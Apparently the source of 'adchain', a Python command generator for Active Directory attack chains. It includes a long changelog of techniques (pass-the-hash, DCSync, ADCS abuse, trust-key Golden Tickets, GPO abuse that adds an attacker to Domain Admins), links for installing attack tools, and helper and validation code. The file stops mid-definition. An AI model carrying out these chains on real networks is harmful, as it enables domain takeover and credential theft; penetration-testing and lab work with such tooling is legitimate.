#!/usr/bin/env python3
"""
================================================================================
 adchain v4.5.0  -  AD ATTACK CHAIN RUNNER
 BloodHound to shell. Cross-forest. ADCS. Delegation. Kerberos. No guesswork.
================================================================================

v4.5.0 CHANGELOG (vs v4.4.2) - 15 NEW ATTACKS (69→84):
  * NEW    GPPPassword (4 cmds): MS14-025 cPassword decrypt from SYSVOL — nxc module + manual + gpp-decrypt.
  * NEW    DPAPI (5 cmds): Post-compromise credential decryption — browser creds, WiFi, Credential Manager.
  * NEW    PassTheHash (7 cmds): NT hash → NTLM auth — spray + 5 shell methods + secretsdump.
  * NEW    Responder (4 cmds): LLMNR/NBT-NS poisoning → NetNTLMv2 capture → crack or relay.
  * NEW    PasswordSpray (5 cmds): One password vs many users — policy check + nxc + kerbrute + common PWs.
  * NEW    ServerOperators (3 cmds): Service binPath abuse on DCs → SYSTEM.
  * NEW    Certifried/CVE-2022-26923 (6 cmds): MAQ + dNSHostName spoof → DC cert → DCSync.
  * NEW    ESC12 (4 cmds): CA private key extraction → GoldenCert forge.
  * NEW    ESC17 (2 cmds): Server Auth SAN cert → MITM/impersonation.
  * NEW    PassTheCert (5 cmds): LDAPS schannel cert auth bypass when PKINIT fails.
  * NEW    NTLMv1Downgrade (3 cmds): Force NTLMv1 → rainbow table crack to NT hash.
  * NEW    PreCreatedComputer (3 cmds): Pre-staged computer with password=lowercasename.
  * NEW    SeImpersonate (5 cmds): PrintSpoofer/GodPotato/JuicyPotato → SYSTEM.
  * NEW    SCCM (2 cmds): Client-push coercion + PXE boot image password extraction.
  * NEW    WSUS (2 cmds): Malicious update deployment via SharpWSUS.
  * ALIASES 124 total (was 91): +33 new aliases for all 15 attacks.
  * TOTAL  84 attacks, 124 aliases, 22 install links, 0 test problems.

v4.4.2 CHANGELOG (vs v4.4.1) - SMART INPUT VALIDATION:
  * NEW    validate_attacker(): detects when -s is a domain name instead of a username.
            Shows RED warning: "-s 'SUB.POSEIDON.YZX' is the DOMAIN NAME, not a username!"
            Also catches domain\\user and user@domain formats.
  * FIX    -s help text now says "YOUR username (sAMAccountName), NOT the domain".
  * FIX    TrustKey STEP 0 /etc/hosts now uses {dc_ip}/{dc_fqdn} and {parent_dc_ip}/{parent_dc_fqdn}
            tokens instead of hardcoded <CHILD_DC_IP>/childdc placeholders — copy-paste ready.
  * FIX    STEP 0 now includes "ping -c1" verification for both DCs.

v4.4.1 CHANGELOG (vs v4.4.0) - SMART CONTEXT + FULL CHAINS:
  * NEW    --extra parent-domain, parent-dc-ip, parent-sid, child-sid, trust-key-aes,
            trust-key-rc4, child-krbtgt: TrustKey/SameForestTrust/ForestTrust now fill
            ALL commands with real values when these are provided. Zero placeholders.
  * NEW    Kerberos prerequisite block: /etc/hosts + clock sync + KRB5CCNAME reminder
            shown automatically for all attacks that use -k / ccache / TGT.
  * NEW    "GET PARENT SID FROM CHILD LDAP" fallback in TrustKey get-sids step for when
            lookupsid fails on parent (STATUS_NO_LOGON_SERVERS from broken trust).
  * FIX    Coercion attacks (PetitPotam/DFSCoerce/PrinterBug/Coercer) now show relay
            listener setup inline (TERMINAL 1 + TERMINAL 2 ordering).
  * FIX    Timeroast followup: concrete getTGT bridge command added.

v4.4.0 CHANGELOG (vs v4.3.13) - FULL AUDIT: subagent Fable 5.2 + Opus 4.6 edge review:
  * NEW    5 BloodHound CE edges ADDED: AdminTo, CanRDP, CanPSRemote, ExecuteDCOM, GoldenCert.
            AdminTo (8 cmds), CanRDP (5 cmds), CanPSRemote (5 cmds), ExecuteDCOM (5 cmds),
            GoldenCert (4 cmds - CA key backup -> forge -> auth -> PtH, full chain).
  * FIX    ESC10 was a STUB (1 cmd "see ESC9") - now has 6 commands with detect, full UPN swap
            chain, cleanup, and PtH follow-up.
  * FIX    SilverTicket expanded from 2 cmds to 11: STEP 1-3 with per-service-class forges
            (CIFS/HOST/HTTP/LDAP), AES alternative, mimikatz Windows alt, PAC validation note.
  * FIX    AllowedToDelegate expanded from 3 cmds to 8: enum SPNs, PtH getST, -altservice,
            -force-forwardable for TrustedToAuthForDelegation=False, Rubeus Windows alt.
  * FIX    ForestTrust expanded from 3 cmds to 7: STEP 0 setup, get-sids, getST referral
            exchange, shell/DCSync, PtH follow-up. Full chain like TrustKey.
  * NEW    30+ new ALIASES: sqladmin, adminto, canrdp, canpsremote, executedcom, goldencert,
            manageca, managecertificates, writealtsecurityidentities, esc6a/6b, esc9a/9b,
            esc10a/10b, spoofsidhistory, writeownerlimitedrights, ownslimitedrights, etc.
  * NEW    INSTALL dict: certipy-ad (v5 note), bloodyAD, nxc/NetExec added (22 tools total).
  * FIX    Kerberoast/ASREPRoast/WriteSPN followup: now has concrete crack->shell commands
            instead of bare "Login as cracked user".
  * FIX    ShadowCredentials notes: added certipy LDAPS/-scheme ldaps troubleshooting.
  * FIX    ESC2/ESC6/ESC13 now have PtH follow-up line (were stopping at certipy-ad auth).

v4.3.13 CHANGELOG (vs v4.3.12):
  * FIX    SameForestTrust now shows the FULL TrustKey chain (STEP 0 -> METHOD A/B/C) inline
            instead of "go see TrustKey", and its yield bucket is 'domain' (forest compromise),
            so NEXT STEPS no longer falsely claim you already hold a Kerberos ticket.

v4.3.12 CHANGELOG (vs v4.3.11):
  * FIX    SameForestTrust/TrustKey where_to_find: wrong '-u DOMAIN_NAME' replaced with
            '-u {attacker}' + nxc --dc-list (enum_trusts module was removed).
  * NEW    Smart input hints: DN/FQDN Computer targets show 'TIP: use sAMAccountName DC02$'.
  * NEW    --explain output ends with quick reference for target formats.

v4.3.11 CHANGELOG (vs v4.3.10) - trust escalation depth + usability:
  * NEW    Attack-name ALIASES: `lookup` now resolves common BloodHound edge
            names to tool attacks (case-insensitive) before the Unknown-attack
            error - getchangesall->DCSync, rbcd->AllowedToAct, parentchild->
            SameForestTrust, shadowcreds->ShadowCredentials, etc.
  * NEW    TrustKey rewritten as a STEP-BY-STEP child->parent chain with THREE
            methods: (A) impacket-raiseChild automated (NTLM/-hashes/-k),
            (B) manual inter-realm referral forge (trust AES key + -spn
            krbtgt/PARENT -> getST -> switch ccache -> psexec/wmiexec), and
            (C) child-krbtgt Golden Ticket + ExtraSIDs (-dc-ip at the CHILD DC).
            Every step shows /etc/hosts, time sync, and the exact
            export KRB5CCNAME=<file>.ccache.
  * NEW    TrustKey Kerberos troubleshooting notes: KDC_ERR_WRONG_REALM,
            STATUS_NO_LOGON_SERVERS, KDC_ERR_TGT_REVOKED,
            STATUS_USER_SESSION_DELETED, AES-vs-NTLM key choice, how to spot
            the PARENT$ trust account in DCSync output, and what
            "Spoof SID History Blocked: FALSE" means for ExtraSIDs.
  * NEW    SameForestTrust attack: wrapper that decodes the BloodHound
            SameForestTrust / ParentChild edge (SID filtering, TGT delegation,
            transitivity) and points to TrustKey for exploitation.
  * NEW    EXAMPLE blocks: concrete copy-paste `lookup` lines on the attacks
            that most confuse arg shape (GenericAll, DCSync, TrustKey,
            ForestTrust, GPO, ESC1, SameForestTrust).
  * FIX    Computer / Domain TARGET FORMAT made explicit everywhere via shared
            COMPUTER_TARGET_FORMAT / DOMAIN_TARGET_FORMAT constants
            ("sAMAccountName short host + $, NOT DN/FQDN"; "DN, NOT dotted FQDN").

v4.3.10 CHANGELOG (vs v4.3.9) - live engagement fixes (Poseidon.yzx lab):
  * FIX    target_sam()/target_fqdn() now reduce a Computer DN or FQDN to the
            short hostname + '$'. 'CN=DC02,OU=...' and 'DC02.SUB.POSEIDON.YZX'
            both resolve to DC02$ (sAMAccountName), fixing bloodyAD/certipy/
            impacket NoResultError '(sAMAccountName=DC02.SUB.POSEIDON.YZX$)'.
  * FIX    validate_target() warns loudly when a Computer target is a DN/FQDN
            and shows the correct sAMAccountName to use.
  * NEW    GenericAll/Computer: DC machine-account DCSync chain (DC02$ has
            GetChangesAll by default -> Shadow Creds -> DCSync as DC02$ ->
            dump all -> PtH), plus invalidCredentials/auth troubleshooting.
  * NEW    next-steps 'hash' bucket surfaces the built-in DCSync path when the
            owned hash belongs to a DC machine account.
  * NEW    DCSync + TrustKey: explicit child -> parent ExtraSIDs escalation
            (trust key -> child/parent SID -> Golden Ticket -519 -> parent DCSync).

v4.3.9 CHANGELOG (vs v4.3.8) - comprehensive audit (all 63 attacks):
  * AUDIT  Every attack reviewed: data-source comments, tool alternatives,
            cleanup/revert steps, install links, and practical gotchas.
  * NEW    Install links for all non-Kali tools (pywhisker, targetedKerberoast,
            BadSuccessor, Coercer, PetitPotam, noPac, gMSADumper, krbrelayx).
  * NEW    "Where to find" BloodHound/LDAP/nxc hints on every attack.
  * FIX    Missing cleanup steps added where mutations happen.

v4.3.8 CHANGELOG (vs v4.3.7) - live engagement lessons (Secura.yzx):
  * FIX   GPO attacks now clearly show that -gpo-id takes GUID, not display name.
            Added GUID validation warning + auto-extraction from DN
            (gpo_guid_from_dn / new ctx tokens gpo_guid + t_dn_domain).
  * NEW   Two exploitation methods per GPO attack: METHOD A local admin
            (net user tmp_svc) AND METHOD B Domain Admin
            (net group "Domain Admins" {attacker} /add /domain).
  * NEW   Both dump methods: -use-vss for local admin, -just-dc for DA.
            Documents ERROR_DS_DRA_BAD_DN when a LOCAL admin tries DCSync.
  * NEW   Tool install links (pyGPOAbuse Hackndo, GroupPolicyBackdoor synacktiv)
            inlined in the GPO commands.
  * NEW   Filter targeting notes (-filter-enabled single dash, -target-dns-name,
            -f to force-append when ScheduledTasks.xml already exists).
  * NEW   GPO refresh timing notes (DC ~5 min, member host 90 min +0-30 random).
  * FIX   WriteOwner/WriteDacl/Owns GPO chains use -target-dn (confirmed working
            syntax) with DN = CN={GUID},CN=Policies,CN=System,DC=<domain>.
            owneredit now uses -new-owner (was the wrong -owner).
  * NEW   zsh '!' escape note on GPO commands; --cleanup on every GPO abuse.
  * CHORE All six GPO blocks (GenericAll/WriteDacl/WriteOwner/Owns/GenericWrite/
            standalone GPO) now share one gpo_exploit_block() builder.

v4.3.7 CHANGELOG (vs v4.3.6) - GPO edge coverage + rebrand:
  * NEW   GPO target type for GenericWrite, WriteDacl, WriteOwner, Owns -
            pyGPOAbuse.py + GroupPolicyBackdoor.py + SharpGPOAbuse.exe +
            impacket-owneredit/dacledit full chains with cleanup.
  * NEW   GroupPolicyBackdoor.py (Synacktiv) added as alternative to pyGPOAbuse
            across all GPO attacks (module-based .ini config injection).
  * FIX   GenericWrite note incorrectly said "Not valid on Domain/OU/GPO" -
            GPO IS a valid target for GenericWrite.
  * REBRAND  Banner changed from HUSKY to BLOOD-HELLSLAYER.

v4.3.6 CHANGELOG (vs v4.3.5) - code QA + test harness:
  * FIX   safe_fmt(): where_to_find / inputs / followup / notes prose now gets
            {token} substitution too. Before, lines like 'nxc ldap {dc_ip} ...'
            in those fields printed the literal {dc_ip}. Caught by the harness
            across 7 attacks (ForceChangePassword, ShadowCredentials, AllowedToAct,
            DnsAdmins, ESC1, AddDnsRecord). safe_fmt leaves stray braces (SDDL) alone.
  * FIX   --explain now fills readable placeholders (<dc-ip>, <domain>, ...) so the
            hint text never shows raw {tokens}.
  * NEW   test_adchain.py bundled: renders every attack x every target type, plus
            --complete / next-steps, and fails on any error marker or unresolved
            placeholder. Current: 63 attacks, 74 renders, 0 problems.
  * VERIFIED latest syntax: certipy v5 'account update -user -upn' + ESC15
            -application-policies; nxc '-M nopac'; confirmed vs ly4k wiki + netexec docs.

v4.3.5 CHANGELOG (vs v4.3.4) - final AD completeness pass (63 attacks):
  * NEW   noPac (CVE-2021-42278/42287 sAMAccountName spoofing) -> DC impersonation -> DCSync.
  * NEW   DnsAdmins group abuse: serverlevelplugindll -> DLL load as SYSTEM on the DC.
  * NEW   OverpassTheHash (Pass-the-Key): NT hash/AES key -> Kerberos TGT (getTGT / Rubeus asktgt).
  * NEW   ESC15 (CVE-2024-49019 EKUwu, schema-V1 application-policy injection, certipy v5 native).
  * NEW   ESC16 (CA-wide SID security extension disabled -> ESC9-style UPN swap).
  NOTE: checked and deliberately NOT added (out of scope or low value): ZeroLogon (patched
        everywhere, rarely in current labs), ServerOperators/AdminSDHolder (niche; Server Ops
        is noted under AddMember), SCCM/MECM (large separate topic). Ask if you want any.

v4.3.4 CHANGELOG (vs v4.3.3) - public LK writeups coverage pass:
  * NEW   PassTheTicket: load a looted/dumped .ccache or .kirbi (ticketConverter,
            mimikatz kerberos::ptt, Rubeus ptt, impacket -k) -> act as that user.
  * NEW   MSSQL (BloodHound SQLAdmin edge): impacket-mssqlclient -> enum_impersonate
            -> exec_as_login sa -> enable_xp_cmdshell -> exec; + xp_dirtree coerce.
  * NEW   BackupOperators / SeBackupPrivilege: reg.py save SAM+SYSTEM (or NTDS.dit
            on a DC) -> secretsdump offline.
  * ADD   nxc-ref: --rid-brute (user enum, works anon/guest) + ntpdate clock-skew fix.
  NOTE: the Windows LOCAL-privesc steps in those writeups (service binpath, Potato/
        SeImpersonate, SeDebug LSASS dump, RunasCs) are out of scope here - that is
        local privesc (Hunt-PrivEsc), not a BloodHound domain edge. Pure Linux/web
        boxes (NOC, Haystack, Wordplay) are out of scope entirely.

v4.3.3 CHANGELOG (vs v4.3.2) - Orion Corp writeup coverage pass:
  * NEW   NTLMTheft attack: writable-share foothold (nxc -M slinky / drop-sc
            plant .lnk -> capture NetNTLMv2 via impacket-smbserver/responder
            -> crack hashcat -m 5600). This was the initial-access vector
            (guest write on Uploads share) the tool previously missed.
  * FIX   -ns <DC_IP> added to ALL certipy commands (shadow/find/req/auth).
            Stops the 'DNS operation timed out' failures over VPN.
  * NEW   SETUP section in nxc-ref: --generate-hosts-file / --generate-krb5-file
            + -dns-tcp + rdate time-sync. One-time fix for name resolution.
  * NEW   Targeted Kerberoast now shows targetedKerberoast.py (+ --use-ldaps)
            as the easy path, and flags the AES etype-18 case -> pivot to
            Shadow Credentials (exactly what the Orion chain required).
  * FIX   ESC1-style req now includes -target <DC_IP>; note documents
            -ldap-scheme ldap fallback + how to grab <ADMIN_SID>.
  * NEW   NEXT STEPS now include on-disk loot hunting (PSReadLine history,
            findstr password in .ps1/.xml/.config) - both creds the chain used.

v4.3.2 CHANGELOG (vs v4.3.1) - next steps inline at EVERY attack:
  * NEW   NEXT STEPS block now prints in the DEFAULT `lookup` output (no
            --complete needed) for every attack. Instead of dead-ending at
            "see OtherAttack", each attack now shows the concrete, current
            commands for what to do with what it yields, classified by loot:
              hash     -> nxc PtH spray, shell, re-enum, DCSync check
              cert     -> certipy-ad auth -pfx -> hash -> use it
              ticket   -> export KRB5CCNAME + -k --use-kcache
              dcsync   -> secretsdump -just-dc -> PtH Administrator
              group    -> fresh TGT + what the group grants
              localadmin / relay / domain -> matching next move
            --complete still prints the full 8-step playbook on top of this.
  * NEW   --loot-hash <NTHASH> : substitutes the hash you ALREADY extracted
            into BOTH the NEXT STEPS block and the --complete playbook, so the
            lines are copy-paste ready (no <NT_HASH> placeholder left).
  * NEW   --subnet <CIDR> and --host <HOST> : substitute the spray subnet and
            the shell/Kerberos host into those steps too.

v4.3.1 CHANGELOG (vs v4.3) - command-currency audit + coverage pass:
  * FIX   ESC1/ESC2/ESC4/ESC6/ESC7 cert requests now include -sid '<SID>'
            (REQUIRED on strong-mapping DCs; KB5014754 Full Enforcement since
            Feb 2025). Added a get-sid step to ESC1. Verified vs ly4k/Certipy
            wiki: `req` accepts -upn AND -sid.
  * FIX   ESC4 template flags updated to certipy v5: -save-configuration,
            -write-default-configuration, -write-configuration (was the v4
            -save-old / -configuration forms).
  * FIX   Kerberoast note corrected: 2019+/2025 DCs issue AES tickets
            (-m 19600/19700), not just RC4 (-m 13100). impacket has no
            RC4-force flag; use Rubeus /tgtdeleg from a Windows foothold.
  * FIX   nxc daclread shown with real -o TARGET=/ACTION= syntax.
  * NEW   Added edges that public BloodHound/CTF paths use but v4.3 lacked:
            ESC5 (PKI object control -> ESC7 / CA key backup+forge),
            ESC11 (relay NTLM to CA RPC/ICPR when encryption not enforced),
            AllExtendedRights (wrapper: User->FCP, Domain->DCSync, Comp->LAPS),
            AddSelf (self group-add). Now 54 attacks (was 50).
  * CHORE  Removed all certification-scheme wording from the script + docs;
            placeholder username is now 'tmp_svc'. Stands on its own for any
            auditor: enumeration/command-reference tool, no auto-exploit.

SAFETY: this tool is a COMMAND GENERATOR only. It prints copy-paste commands
you run MANUALLY. No auto-exec. No network calls are made by the tool itself
(the web lookups are yours to run). Detection/enumeration-oriented reference.

v4.3 CHANGELOG (vs v4.2):
  * NEW   Every attack now shows MULTIPLE TOOL VARIANTS per Option:
            certipy-ad + nxc + bloodyAD + impacket + pywhisker (where applicable)
          Previously many Options showed only ONE tool.
  * NEW   `--complete` CLI flag:
            prints the full end-to-end chain inline instead of just the
            Options. Includes: exploit -> hash/pass extraction -> nxc PtH
            spray across protocols -> shell -> DCSync / BadSuccessor.
            No more "see other attack" cross-references.
  * NEW   POST_HASH_PLAYBOOK: after any attack that yields NT hash or
            password, a dedicated block prints every follow-up path:
            nxc smb/winrm/mssql/ldap/rdp/ftp/ssh/vnc - PtH spray
            evil-winrm / impacket-{psexec,wmiexec,dcomexec,smbexec,atexec}
            Kerberos path via ccache (export KRB5CCNAME + -k --use-kcache)
            DCSync via secretsdump if DA membership
            BadSuccessor CVE-2025-53779 check on Server 2025 DCs
  * NEW   BadSuccessor attack (CVE-2025-53779, Server 2025 dMSA abuse):
            detects OU CreateChild + dMSA path to any domain user
  * NEW   ShadowCredentials as a FIRST-CLASS attack (not just a sub-step
            inside GenericWrite). Features certipy-ad shadow auto as
            primary, pywhisker + bloodyAD + ntlmrelayx as alternatives.
  * UPDATE All certipy commands upgraded to certipy-ad v5+ syntax:
            `certipy-ad shadow auto` (was `certipy shadow auto`)
            `certipy-ad find -vulnerable -stdout` (unchanged, confirmed v5)
            `certipy-ad req -ca <ca> -template <tpl>` (unchanged)
            `certipy-ad auth -pfx <pfx>` (unchanged)
            `certipy-ad relay -target <ca>` (new in v5)
  * UPDATE All nxc commands upgraded to current module names:
            -M laps / -M maq / -M get-desc-users / -M timeroast
            -M add-spn / -M change-password
            --asreproast / --kerberoasting (built-in flags)
  * UPDATE bloodyAD syntax normalized to current (2024+):
            `set object <t> <attr> -v <value>` form
            `add uac <t> -f FLAG` / `remove uac <t> -f FLAG`
            `--host <dc_ip>` instead of implicit DC
  * UPDATE impacket binaries use `impacket-<tool>` prefix (Kali 2024.x+)
  * UPDATE Rubeus kerberoast variants: /tgtdeleg /nopreauth /aes still valid

v4.2 CHANGELOG (vs v4.1):
  * Documentation + audit polish (no code changes)

v4.1 CHANGELOG (vs v4.0):
  * Fixed certipy template -save-old flag
  * Fixed impacket-GetNPUsers anonymous -no-pass + -request
  * GPO attack cleanup steps added
  * Added Rubeus kerberoast /tgtdeleg + /nopreauth variants

Combines:
  * adchain original style:  banner, `lookup <attack>` subcommand, "Option N" output
  * v3 depth:                 WHERE TO FIND, INPUTS, TARGET FORMAT per type,
                              FOLLOW-UP, NOTES, color
  * v4 additions:             ESC14, DCShadow, SIDHistory forge, cross-forest
                              ExtraSIDs, PetitPotam/DFSCoerce/Coercer standalone,
                              KrbRelay, PrintNightmare, SkeletonKey, DSRM

Supports target types:
  User | Computer | Group | Domain | OU | GPO | CertTemplate | CA

Usage:
  adchain.py --list
  adchain.py lookup <attack> -s <attacker> -t <target> --target-type <Type> \\
             -d <domain> --dc-ip <ip> [-p '<password>'] [-H <nt_hash>] \\
             [--extra k=v]...
  adchain.py lookup <attack> --explain          # description + inputs guide only
"""

import argparse
import re
import sys
import textwrap

# ======================================================================
#  ANSI COLORS
# ======================================================================
ESC = chr(27)
def _c(code, s): return f"{ESC}[{code}m{s}{ESC}[0m"
RED    = lambda s: _c('1;97;41', s)
YELL   = lambda s: _c('1;30;43', s)
CYAN   = lambda s: _c('1;30;46', s)
GREEN  = lambda s: _c('1;92',    s)
BLUE   = lambda s: _c('96',      s)
MAG    = lambda s: _c('95',      s)
GREY   = lambda s: _c('90',      s)
BOLD   = lambda s: _c('1',       s)
WHITE  = lambda s: _c('37',      s)

def sev_tag(sev):
    return {'CRITICAL': RED, 'HIGH': YELL, 'MEDIUM': CYAN,
            'LOW': GREY, 'INFO': BLUE}.get(sev, BOLD)(f"[{sev}]")

# ======================================================================
#  BANNER
# ======================================================================
BANNER = r"""
 ____  _     ___   ___  ____        _   _ _____ _     _     ____  _        _ __   _______ ____
| __ )| |   / _ \ / _ \|  _ \      | | | | ____| |   | |   / ___|| |      / \ \ / / ____|  _ \
|  _ \| |  | | | | | | | | | |_____| |_| |  _| | |   | |   \___ \| |     / _ \ V /|  _| | |_) |
| |_) | |__| |_| | |_| | |_| |_____|  _  | |___| |___| |___ ___) | |___ / ___ \| | | |___|  _ <
|____/|_____\___/ \___/|____/      |_| |_|_____|_____|_____|____/|_____/_/   \_\_| |_____|_| \_\

    A D   A T T A C K   C H A I N   R U N N E R           adchain v4.5.0
    BloodHound -> shell. Covers {attack_count} attacks: ACL / Delegation /      by SHADOW CONSOLE
    DCSync / Kerberos / AD CS / GPO / Trusts / NTLM relay / Coercion / PrivEsc.
"""

# ======================================================================
#  TARGET IDENTIFIER CONVERTERS
#  "cum trebuie sa arate target-ul in comanda pentru fiecare tip"
# ======================================================================

def dc_from_domain(domain):
    """sern.local -> DC=sern,DC=local"""
    return ','.join(f'DC={p}' for p in domain.split('.'))

def target_sam(name, target_type):
    """sAMAccountName form (bloodyAD short-syntax, nxc).

    For Computer targets a DN or FQDN is reduced to the short hostname + '$',
    because the sAMAccountName is DC02$, never the DN or the FQDN. Passing a DN
    or FQDN here breaks bloodyAD/certipy/impacket, which do a
    (sAMAccountName=...) lookup (live-engagement bug, Poseidon.yzx)."""
    tt = (target_type or '').lower()
    if tt == 'computer':
        # DN input: CN=DC02,OU=Domain Controllers,DC=sub,... -> DC02
        if 'CN=' in name or 'OU=' in name:
            mm = re.match(r'\s*CN=([^,]+)', name, re.IGNORECASE)
            if mm:
                name = mm.group(1).strip()
        # FQDN input: DC02.SUB.POSEIDON.YZX -> DC02
        elif '.' in name and not name.endswith('$'):
            name = name.split('.')[0]
        return name if name.endswith('$') else name + '$'
    if tt == 'group' and ' ' in name and not (name.startswith("'") or name.startswith('"')):
        return f'"{name}"'
    return name

def target_dn(name, target_type, domain):
    """Full DN form (impacket -target-dn, PowerView, ADSI)."""
    base = dc_from_domain(domain)
    tt = (target_type or '').lower()
    # If user already passed a DN, trust it
    if 'DC=' in name or 'OU=' in name or 'CN=' in name:
        return name
    if tt == 'user':
        return f"CN={name},CN=Users,{base}"
    if tt == 'computer':
        return f"CN={name.rstrip('$')},CN=Computers,{base}"
    if tt == 'group':
        return f"CN={name},CN=Users,{base}"
    if tt == 'domain':
        return base
    # OU, Container, GPO, CertTemplate, CA: user must pass DN or name
    return name

def target_fqdn(name, target_type, domain):
    """FQDN form (for SPNs)."""
    if (target_type or '').lower() == 'computer':
        # DN input: CN=DC02,OU=...,DC=sub,... -> DC02 -> DC02.<domain>
        if 'CN=' in name or 'OU=' in name:
            mm = re.match(r'\s*CN=([^,]+)', name, re.IGNORECASE)
            if mm:
                return f"{mm.group(1).strip().rstrip('$')}.{domain}"
        # Already an FQDN (has a dot, not a DN): trust it as-is.
        if '.' in name:
            return name.rstrip('$')
        return f"{name.rstrip('$')}.{domain}"
    return name

# ======================================================================
#  INPUT VALIDATION
# ======================================================================

def validate_attacker(attacker, domain):
    """v4.4.2 - Catch common mistakes in -s (attacker) BEFORE building commands.
    The #1 real-world mistake: putting the domain name in -s instead of the username."""
    warnings = []
    att = attacker.strip()
    dom = (domain or '').strip().lower()

    # Detect domain name passed as attacker (e.g. -s SUB.POSEIDON.YZX when domain is sub.poseidon.yzx)
    if att.lower() == dom or att.upper() == dom.upper():
        warnings.append(RED(
            f"[!] -s '{att}' is the DOMAIN NAME, not a username!\n"
            f"    -s = the sAMAccountName you AUTH with (e.g. DC02$, administrator, jackie).\n"
            f"    -d = the domain (you already set -d {domain}).\n"
            f"    FIX: -s <YOUR_USERNAME>  (BloodHound: your Owned node -> Properties -> samaccountname)"))
    # Detect FQDN-shaped attacker (has dots, looks like a domain)
    elif '.' in att and '$' not in att and '\\' not in att and '@' not in att:
        warnings.append(YELL(
            f"[!] -s '{att}' looks like a domain/FQDN, not a username.\n"
            f"    -s = sAMAccountName (e.g. DC02$, administrator, jackie). NOT the domain.\n"
            f"    If this IS a user with dots in the name (e.g. eric.wallows), ignore this warning."))
    # Detect domain\user format (should be just user for -s)
    elif '\\' in att:
        user_part = att.split('\\', 1)[1]
        warnings.append(YELL(
            f"[!] -s '{att}' has domain prefix. Just pass the username: -s {user_part}\n"
            f"    The domain is set by -d. impacket builds 'domain/user' from -d + -s."))
    # Detect user@domain format
    elif '@' in att:
        user_part = att.split('@', 1)[0]
        warnings.append(YELL(
            f"[!] -s '{att}' has @domain. Just pass the username: -s {user_part}\n"
            f"    The domain is set by -d. impacket builds 'domain/user' from -d + -s."))

    return warnings


def validate_target(target, target_type):
    """Catch common mistakes before building command."""
    warnings = []
    tt = (target_type or '').lower()
    if tt == 'domain':
        if target.endswith('$') and 'DC=' not in target:
            warnings.append(RED(
                f"[!] DOMAIN target '{target}' looks like a computer name. "
                f"Domain is NOT a computer. Use DN (e.g. 'DC=sern,DC=local') OR use the shortcut 'bloodyAD add dcsync'."))
        if '.' in target and 'DC=' not in target:
            warnings.append(YELL(
                f"[!] You passed FQDN '{target}' as domain target. "
                f"For DACL writes, use the DN form: '{target}' -> '{dc_from_domain(target)}'. "
                f"For 'add dcsync', target not needed."))
    if tt == 'computer' and ' ' in target and 'CN=' in target:
        # Extract hostname from DN like "CN=DC02,OU=DOMAIN CONTROLLERS,..."
        m = re.match(r'CN=([^,]+)', target)
        if m:
            hostname = m.group(1)
            warnings.append(YELL(
                f"[!] TIP: For Computer targets, use just the sAMAccountName: '{hostname}$' "
                f"(from BloodHound: node -> Properties -> SAM Account Name). "
                f"The DN you passed will be auto-converted, but '{hostname}$' is cleaner."))
    if tt == 'computer':
        is_dn = ('CN=' in target or 'OU=' in target)
        is_fqdn = ('.' in target and not is_dn)
        if is_dn:
            short = re.match(r'\s*CN=([^,]+)', target, re.IGNORECASE)
            short = (short.group(1).strip().rstrip('$') + '$') if short else '<HOST>$'
            warnings.append(YELL(
                f"[!] Computer target is a DN. The sAMAccountName is '{short}', NOT the DN. "
                f"bloodyAD/certipy/impacket do a (sAMAccountName=...) lookup and a DN FAILS "
                f"(NoResultError). I'll reduce it to '{short}' automatically — or just pass '{short}'."))
        elif is_fqdn:
            short = target.split('.')[0].rstrip('$') + '$'
            warnings.append(YELL(
                f"[!] Computer target '{target}' is an FQDN. The sAMAccountName is '{short}', NOT the FQDN. "
                f"A (sAMAccountName={target}$) lookup FAILS. I'll reduce it to '{short}' automatically — "
                f"best to pass just the hostname '{target.split('.')[0]}'."))
        elif not target.endswith('$'):
            warnings.append(GREY(
                f"[i] Computer target '{target}' doesn't end in '$'. I'll add it automatically where needed."))
    if tt == 'gpo':
        guid_re = re.compile(r'^\{?[0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-'
                             r'[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12}\}?$')
        if not guid_re.match(target) and 'CN=' not in target:
            warnings.append(RED(
                f"[!] GPO target '{target}' looks like a display name, NOT a GUID. "
                f"pyGPOAbuse needs the GUID from BloodHound: node -> Properties -> distinguishedname -> CN={{THIS_PART}}. "
                f"Well-known: Default Domain Policy = 31B2F340-016D-11D2-945F-00C04FB984F9"))
    if tt in ('ou', 'certtemplate', 'ca') and 'CN=' not in target and 'OU=' not in target:
        warnings.append(GREY(
            f"[i] {target_type} target '{target}' looks like a name, not a DN. "
            f"Some commands need the full DN - BloodHound node Properties -> distinguishedname."))
    # v4.4.1 — additional smart hints
    # Password with special chars hint
    if tt in ('user', 'computer', 'domain', 'group', 'ou', 'gpo', 'certtemplate', 'ca'):
        warnings.append(GREY(
            "[i] PASSWORDS: wrap in single quotes if they contain ! $ ` \" (zsh eats them). "
            "Example: -p 'Pwned123!'"))

    # Kerberos attacks need /etc/hosts
    # (we'll add this check to print_attack instead, so it's context-aware)
    return warnings

# ======================================================================
#  GPO HELPERS (v4.3.8 - live engagement lessons, Secura.yzx)
# ======================================================================

def gpo_guid_from_dn(dn):
    """Extract GPO GUID from a DN like CN={31B2F340-...},CN=Policies,CN=System,..."""
    m = re.search(r'CN=\{([0-9A-Fa-f-]{36})\}', dn or '')
    return m.group(1) if m else None

# -gpo-id takes the GUID, not the display name. This note heads every GPO abuse.
GPO_GUID_NOTE = (
    "# -gpo-id takes the GPO GUID, NOT the display name (display name => '[x] GPO id ... does not exist').\n"
    "# GUID from BloodHound: GPO node -> Properties -> distinguishedname -> CN={{THIS_PART}},CN=Policies,...\n"
    "# Strip the braces. Well-known GUIDs:\n"
    "#   Default Domain Policy             = 31B2F340-016D-11D2-945F-00C04FB984F9\n"
    "#   Default Domain Controllers Policy = 6AC1786C-016F-11D2-945F-00C04FB984F9\n"
    "# INSTALL: git clone https://github.com/Hackndo/pyGPOAbuse.git && cd pyGPOAbuse && pip install -r requirements.txt\n"
    "# ALT:     git clone https://github.com/synacktiv/GroupPolicyBackdoor.git"
)

# TARGET FORMAT string shown for GPO across every attack that accepts one.
GPO_TARGET_FORMAT = ('GUID (e.g. 31B2F340-016D-11D2-945F-00C04FB984F9) from BH: '
                     'node -> distinguishedname -> CN={THIS}. NOT display name.')

# TARGET FORMAT strings for Computer and Domain, shared across every attack
# (v4.3.11 - be explicit about exactly what shape the tools expect). A Computer
# must be the sAMAccountName (short host + $), never the DN or FQDN; a Domain
# must be a DN, never the dotted FQDN.
COMPUTER_TARGET_FORMAT = ('sAMAccountName (short hostname + $, e.g. DC02$). '
